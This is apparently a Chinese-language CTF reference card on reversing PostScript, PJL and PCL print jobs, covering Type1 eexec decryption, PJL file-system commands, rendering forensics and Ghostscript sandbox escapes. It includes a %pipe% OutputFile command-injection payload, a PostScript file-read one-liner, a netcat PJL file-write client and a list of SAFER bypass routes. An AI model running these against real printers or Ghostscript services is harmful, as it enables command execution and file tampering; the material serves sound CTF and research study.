---
title: PostScript / PJL / PCL 打印语言逆向
categories: ["reverse"]
topics:
  - PostScript 栈式语言与字典机制
  - PJL 打印作业控制与写文件原语
  - Type1/Type4 字体 eexec 加密与 CharStrings
  - 打印任务注入与解释器沙箱逃逸
  - Ghostscript / mutool 渲染取证
signals:
  - "%!ps-adobe"
  - "@pjl"
  - "eexec"
  - "charstrings"
  - "setpagedevice"
  - ".pjl"
  - "pcl"
  - "ps2pdf"
load_when: 拿到 .ps/.eps/.pjl/.pcl 或嵌入 Type1 字体的文档、或者面对打印机服务端口时加载
---

# PostScript / PJL / PCL 打印语言逆向

> **适用版本**: PostScript Level 1–3 / Ghostscript 9.50–10.09 / Type1 字体规范 v1.1 / PJL 各家实现
> **最后更新**: 2026-12-04
> **覆盖**: PS 栈式语义、字典与过程、Type1 字体 eexec 解密与 CharStrings、PJL 命令族与写文件原语、PCL 简记、打印任务注入到 flag 渲染取出的完整链路
> **参考**: Ghostscript 官方文档、Type 1 Font Format、NCC Group Lexmark PJL 目录穿越研究

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 文件头 `%!PS-Adobe-3.0` / `%!PS-Adobe-2.0 EPSF-2.0`：纯 PostScript 程序，可直接执行。
- 以 UEL 序列开头：`\033%-12345X`（ESC + `%-12345X`），表示「万能退出序列」，后面通常紧跟 `@PJL ...`，说明这是复合打印作业流（PJL 包裹 PS 或 PCL）。
- 扩展名 `.ps` `.eps` `.prn` `.pjl` `.pcl` `.spl` `.xps`；PDF 里出现 `/Subtype /Type1`、`/FontFile`（Type1）、`/FontFile3`（CFF）说明字体是攻击面。
- 字符串里出现 `eexec`、`CharStrings`、`.notdef`、`/Private`、`setpagedevice`、`currentpagedevice`、`%pipe%`、`%disk`：这是「可执行 PS + 字体加密」或「沙箱逃逸尝试」的强信号。
- 目标是打印机固件镜像而非打印流时：常见 ARM/MIPS 架构，`file` 未必认得出，需按 `binwalk` 拆出文件系统再定位 PJL 处理函数。

### 5 分钟命令清单

```bash
# 1) 首字节与文件类型
xxd -l 64 target.bin
file target.bin

# 2) 抓关键结构：PJL 命令、UEL、PS 头
grep -aobE '@PJL [A-Z]+' target.bin | head -50
grep -aob 'eexec' target.bin
grep -aob 'CharStrings' target.bin

# 3) 拆出打印流：UEL 分段
python3 - <<'PY'
d=open('target.bin','rb').read()
parts=d.split(b'\x1b%-12345X')
print('segments:',len(parts), [len(p) for p in parts][:10])
PY

# 4) 试渲染（失败信息极有价值）
gs -dSAFER -dBATCH -dNOPAUSE -sDEVICE=png16m -r150 -sOutputFile=out-%d.png target.ps 2>&1 | head -30

# 5) 字体面：提取 PFB/PFA 并解密
python3 -c "from fontTools.t1Lib import *; print(read('font.pfb'))"
```

### 现象 → 推断

| 现象 | 推断 |
| --- | --- |
| 文件头 `%!PS-Adobe`，但 `gs` 报 `undefined in --execute--` | 缺少自定义过程定义或依赖特定 interpreter 扩展，需补齐 `def` 后再跑 |
| 出现 `/Helvetica findfont` 之后立刻 `setpagedevice` | 可能在做 sandbox 探测，注意 `OutputFile`/`PermitFileWriting` 参数 |
| `eexec` 后紧跟一大段十六进制 ASCII | Type1 私有字典加密段，需 `r=55665` 解密 |
| `\033%-12345X@PJL ENTER LANGUAGE=POSTSCRIPT` | 前面是 PJL 控制层，真正的 PS 在 ENTER LANGUAGE 之后；解析必须从 PJL 层开始 |
| `@PJL FSDIRLIST` / `FSQUERY` 有回显但 `FSET` 无回显 | 设备允许读文件系统但写被策略限制，需换路径或换命令（`FSAPPEND`） |
| PCL 头 `\033E` `\033&l0O` `\033*p...X` | HP PCL 光栅流，flag 可能以位图形式藏在光栅数据里 |

## 核心知识点

### PostScript 语言模型

PostScript 是后缀式（RPN）栈语言，所有对象都在操作数栈上：数字直接入栈，`/name` 是**字面量名**（压入 name 对象本身，不求值），不加斜杠的 `name` 会从字典里**求值**。核心操作：

- `def`：`/x 42 def` 把 42 绑定到 x（当前字典）。
- `bind`：把过程中查到的操作符提前绑定为直接引用，加速执行；这对逆向很重要——`bind` 后的过程在字符串形式里已看不出符号解析，需按 `/proc load` 反查（需实测细节随 Ghostscript 版本变化）。
- `showpage`：输出当前页到设备（这是「渲染成图」的关键触发点）。
- `dict` / `begin` / `end` / `def` 构成命名空间；字典栈决定可见性。
- 常见输出算子：`moveto lineto curveto stroke fill show`，`findfont` + `scalefont` + `setfont` 用于取字体。

栈上取 flag 的典型玩法：flag 在文件里被拆成多个 `(...)` 字符串或数字，观察渲染结果前先 `==` 打印到 stderr：

```postscript
% 在末尾插入，直接看栈/变量
(FLAGPART) =
/secret load ==
```

### Type1 字体与 eexec 加密

Type1 字体把 **Private 字典 + CharStrings** 加密后再写成十六进制（PFA）或二进制段（PFB）。加密算法（来自 Type 1 Font Format）：

```
c1 = 52845, c2 = 22719
cipher = plain XOR (r >> 8)
r = ((cipher + r) * c1 + c2) & 0xFFFF
```

初始 `r = 55665`；解密用同一函数（用密文字节参与递推）。约定上解密后要丢弃前 4 个随机明文字节（长度混淆固定为 4）。`CharStrings` 是字形名 → 字形程序的字典，`.notdef` 是必须存在的兜底字形；CTF 里常把 flag 塞进某个字形程序、或塞进 `/Private` 里自定义的键。

### PJL 命令族

PJL 是 HP 定义的「作业级」控制语言，行式、以 `@PJL` 开头，全部操作在 UEL 之后。危险子集：

| 命令 | 作用 |
| --- | --- |
| `@PJL SET <变量>=<值>` | 设置环境变量，如 `PAPER=A4`、`COPIES=10` |
| `@PJL ENTER LANGUAGE=POSTSCRIPT` | 切换后续字节流由 PS 解释器接管 |
| `@PJL FSDOWNLOAD FORMAT:BINARY SIZE=n NAME="0:\x"` | 下载文件到设备文件系统 |
| `@PJL FSET` / `@PJL FSAPPEND` | 创建/追加文件 |
| `@PJL FSDIRLIST` / `FSQUERY` / `FSUPLOAD` | 列目录 / 查文件 / 上传（读）文件 |
| `@PJL RDYMSG` / `@PJL DISPLAY` | 改面板显示（可作侧信道） |
| `@PJL INFO ID` / `ID` / `CONFIG` | 设备指纹 |

写文件的常见参数语义（各家实现有差异，需实测）：`NAME="path"`、`SIZE=n`，随后是裸数据，以 `@PJL END DATA` 结束。Lexmark 的 `LDLWELCOMESCREEN` 命令是典型案例：`FILE=` 参数作为路径直接传进 `open(filename, O_WRONLY|O_CREAT|O_EXCL, 0777)`，且函数结尾 `remove(filename)`，所以只能**临时**写、且父目录必须已存在——这类「写后删」原语在真实漏洞里靠竞态或崩溃触发（ABRT hook）来利用。

### 攻击链与利用面

- **打印任务注入**：把恶意 PJL/PS 混入正常打印流，打印机解析时执行；常见入口是 9100/tcp（RAW）、631（IPP）、515（LPD）。
- **解释器沙箱逃逸**：Ghostscript 自 9.50 起默认开启 `-dSAFER`。历史逃逸路径包括 `%pipe%command` IODevice、`setpagedevice` 的 `OutputFile` 指到 `%pipe%`、`.forceput` 改 `PermitFileWriting`、`-dDELAYBIND` + `.bindnow` 时序缺陷。CTF 里若给了 `-dNOSAFER` 就等于给了任意读文件。
- **flag 渲染读出**：让解释器把 flag 作为文本/字形画到页面上，再用 `gs -sDEVICE=png16m` 转图 OCR，或直接 `ps2pdf` 后 `mutool draw -F txt` 抽文字。

## 攻击链与解题流程

### Step 1 判定层级：裸 PS 还是 PJL 包裹

```bash
python3 - <<'PY'
d=open('target.prn','rb').read()
print('UEL count:', d.count(b'\x1b%-12345X'))
i=d.find(b'\x1b%-12345X')
print('first UEL at', i)
print('after UEL:', d[i:i+80])
PY
```

若存在 UEL，先按 PJL 解析；PJL 段是纯 ASCII 行，PS/PCL 段从 `ENTER LANGUAGE` 之后开始。

### Step 2 抽出 PS 段并静态读一遍

```bash
python3 - <<'PY'
import re
d=open('target.prn','rb').read()
m=re.search(rb'@PJL ENTER LANGUAGE=POSTSCRIPT\s*\r?\n', d, re.I)
ps=d[m.end():] if m else d
open('extract.ps','wb').write(ps)
print(len(ps), ps[:60])
PY
grep -nE '/(flag|secret|key)[^ ]*' extract.ps | head
```

### Step 3 处理 eexec 加密段

```bash
python3 scripts/t1decrypt.py extract.ps > decrypted.txt
grep -n 'CharStrings\|Private\|notdef' decrypted.txt | head -20
```

### Step 4 渲染取证

```bash
gs -dSAFER -dBATCH -dNOPAUSE -sDEVICE=png16m -r200 -dTextAlphaBits=4 \
   -dGraphicsAlphaBits=4 -sOutputFile=page-%d.png extract.ps
# 文本层直接抽
mutool draw -F txt -o out.txt extract.ps
# 需要 PS 内嵌 PS 流时（判题环境才用）
gs -dDOPS -sDEVICE=txtwrite -o out.txt extract.ps
```

### Step 5 反过来：构造最小 PS 让解释器吐出文件

在允许 `-dNOSAFER` 的判题环境里，读文件最直接：

```postscript
/etc/flag.txt (r) file 4096 string readstring pop =
```

若只剩写权限，可 `setpagedevice` 改 `OutputFile`，或走 `%pipe%`（受 SAFER 限制）：

```postscript
<< /OutputFile (%pipe%id > /tmp/o) >> setpagedevice
```

> 仅推测/需实测：具体能不能成功取决于 gs 版本与 `LockFilePermissions`、`PermitFileWriting` 的当前值。

### Step 6 验证：确认 flag 真的出来了

```bash
strings -n 4 page-*.png | grep -iE 'flag|ctf' || true
# 用 OCR 兜底
for f in page-*.png; do tesseract "$f" - 2>/dev/null | grep -iE 'flag|ctf'; done
```

## 常见变体与绕过

- **`bind` 混淆**：大量过程先 `bind` 再 `def`，静态看只剩操作符序列；用 `/proc load` 打印或逐段 `==` 观察求值结果。
- **字符串转码**：flag 以 `<>` 十六进制串或 `(\xyz)` 八进制转义出现，需先 `print`/`==` 才能显形。
- **Type3 字体**：Type3 的 CharStrings 是**明文 PS**（不用 eexec），允许调用全语言特性，直接当程序读。
- **Type4 / CFF（`/FontFile3`）**：Type2 charstring 二进制，操作数栈上限 48，`callsubr/callgsubr` 索引偏移（bias）易错，建议用 fontTools 导出。
- **PCL 变体**：`\033E` 重置、`\033*p+nX` 传光栅行、`\033*rB` 设分辨率；flag 常被画进位图，需自行拼行。
- **SAFER 绕过历史**：`%pipe%` 被 `.setsafe` 封后，仍有通过 `PermitFileReading` 数组漏项、`OutputFile` + `%disk` 组合的绕过报告；新版本已修补，务必核对版本。
- **反调试/自毁**：PS 里可 `currentfile` 读取自身字节做校验，改动即 `quit`；定位 `currentfile` 与 `readstring` 组合是关键。

## 工具与脚本模板

### Type1 eexec 解密（Python，可直接跑）

```python
#!/usr/bin/env python3
# 解密 PFA/PFB 里的 eexec 段，输出明文 PS
import sys, re

c1, c2 = 52845, 22719

def decrypt(data: bytes, r: int = 55665) -> bytes:
    out = bytearray()
    for ch in data:
        plain = ch ^ (r >> 8)
        r = ((ch + r) * c1 + c2) & 0xFFFF
        out.append(plain)
    return bytes(out)

def dehex(s: str) -> str:
    s = re.sub(r'\s+', '', s)
    return bytes.fromhex(s)

raw = open(sys.argv[1], 'rb').read()
i = raw.find(b'eexec')
head, body = raw[:i + 5], raw[i + 5:]
m = re.search(rb'(?:^|\n)([0-9A-Fa-f\s]{64,})\n', body)
hexs = m.group(1).decode()
dec = decrypt(dehex(hexs))
sys.stdout.buffer.write(head + b'\n' + dec[4:])   # 丢弃前 4 字节随机明文
```

### 拆 PFB 段（Python）

```python
import sys, struct
d = open(sys.argv[1], 'rb').read()
assert d[:2] == b'\x80\x01', 'not PFB'
i, n = 2, 0
while i + 6 <= len(d):
    typ = d[i]; ln = struct.unpack('<I', d[i + 1:i + 5])[0]; i += 6
    seg = d[i:i + ln]; i += ln
    open(f'seg{n}_{typ}.bin', 'wb').write(seg)
    print(n, 'type', {1: 'ASCII', 2: 'BINARY'}.get(typ, typ), ln)
    n += 1
```

### PJL 写文件客户端（bash + nc）

```bash
# 注意：仅在授权的本地靶机/模拟器上使用
P='\033%-12345X'
{
  printf "${P}@PJL FSDOWNLOAD FORMAT:BINARY SIZE=11 NAME=\"0:/tmp/x\"\r\n"
  printf 'hello world'
  printf "\r\n@PJL END DATA\r\n${P}"
} | nc -w3 127.0.0.1 9100
```

### 批量渲染 + 文本抽取

```bash
for f in *.ps *.prn; do
  gs -q -dSAFER -dBATCH -dNOPAUSE -sDEVICE=txtwrite -o "${f}.txt" "$f" 2>/dev/null
done
grep -hiE 'flag\{|ctf\{' *.txt
```

## 易错点与验证

| 现象 | 原因 | 处理 |
| --- | --- | --- |
| `gs` 报 `Unrecoverable error: invalidfileaccess` | SAFER 默认开启，禁止读任意文件 | 只有判题授权环境才加 `-dNOSAFER`；否则改让解释器把内容画到页面 |
| 解密出的 eexec 段仍是乱码 | 用了 PFA 十六进制而没去空白，或 PFB 直接对二进制段用 `dehex` | PFA 先 `re.sub(r'\s+','')`；PFB 二进制段跳过 `dehex` 直接 `decrypt` |
| 丢弃的 4 字节不对，后续解析全错 | Type1 约定前 4 字节为随机填充 | 固定丢掉解密结果前 4 字节再看 `dup /Private` 之类结构 |
| `@PJL FSET` 无任何回显 | 回显只在 FSDIRLIST/FSQUERY 等读命令上，写命令本身成功也可能静默 | 用 `@PJL FSDIRLIST NAME="0:/" ENTRY=1 COUNT=99` 二次确认 |
| `mutool draw -F txt` 抽不到文字 | 文字以字形轮廓（Type3/CFF）绘制，无字符编码 | 转成位图再 OCR，或直接解密字体程序读 CharStrings |
| `setpagedevice` 报 `/undefined` | 参数名拼错或该版本禁止改 `OutputFile` | 用 `currentpagedevice { exch ==only ( = ) print 64 string cvs print (\n) print } forall` 枚举可用键 |
| 渲染出的页面是空白 | 缺少 `showpage`，或内容画在 `save/restore` 之外被回滚 | 在末尾补 `showpage`，检查 `restore` 是否清掉了绘制状态 |

## 进阶方向

- Ghostscript 的 `.forceput`、`%disk#%` IODevice、`.libfile` 等内部接口是历次沙箱逃逸的核心，读 `Language.html` 的 SAFER 小节逐条对照。
- 打印机固件逆向：`hydra`（Lexmark）这类多协议守护进程用 IDA 看 PJL 命令注册表（`pjlpGrowCommandHandler` 模式），逐个命令审计参数解析与 `open()/remove()`。
- Charstring 解释器漏洞（BLEND 的 `op_sp` 越界、CVE-2015-0093）是字体方向的经典样本，理解操作数栈的 24/48 上限与四项边界检查即可快速定位同类缺陷。
- IPP (631) 上的属性注入、`document-format` 混淆、XPS 与 PS 解析器差异，都是 CTF 之外的实战面。
- 自动化：把「UEL 分段 → PJL 命令提取 → PS 执行 → 位图 OCR」串成一条流水线，配合 `--timeout` 防挂死。

## 参考来源

- [Ghostscript Language Reference](https://ghostscript.readthedocs.io/en/latest/Language.html) — 访问于 2026-12-04
- [Ghostscript Use / Command Line Reference](https://ghostscript.readthedocs.io/en/latest/Use.html) — 访问于 2026-12-04
- [MuPDF mutool 工具文档](https://mupdf.readthedocs.io/en/latest/tools/mutool.html) — 访问于 2026-12-04
- [fontTools t1Lib 文档](https://fonttools.readthedocs.io/en/latest/t1Lib.html) — 访问于 2026-12-04
- [t1utils（t1disasm / t1asm / t1ascii / t1binary）](https://github.com/kohler/t1utils) — 访问于 2026-12-04
- [One font vulnerability to rule them all #1（Type1 eexec 与 Charstring 细节）](https://projectzero.google/2015/07/one-font-vulnerability-to-rule-them-all.html) — 访问于 2026-12-04
- [Analyzing a PJL directory traversal vulnerability – Lexmark MC3224i (part 2)](https://www.nccgroup.com/research/analyzing-a-pjl-directory-traversal-vulnerability-exploiting-the-lexmark-mc3224i-printer-part-2/) — 访问于 2026-12-04
- [PRET: Printer Exploitation Toolkit](https://github.com/RUB-NDS/PRET) — 访问于 2026-12-04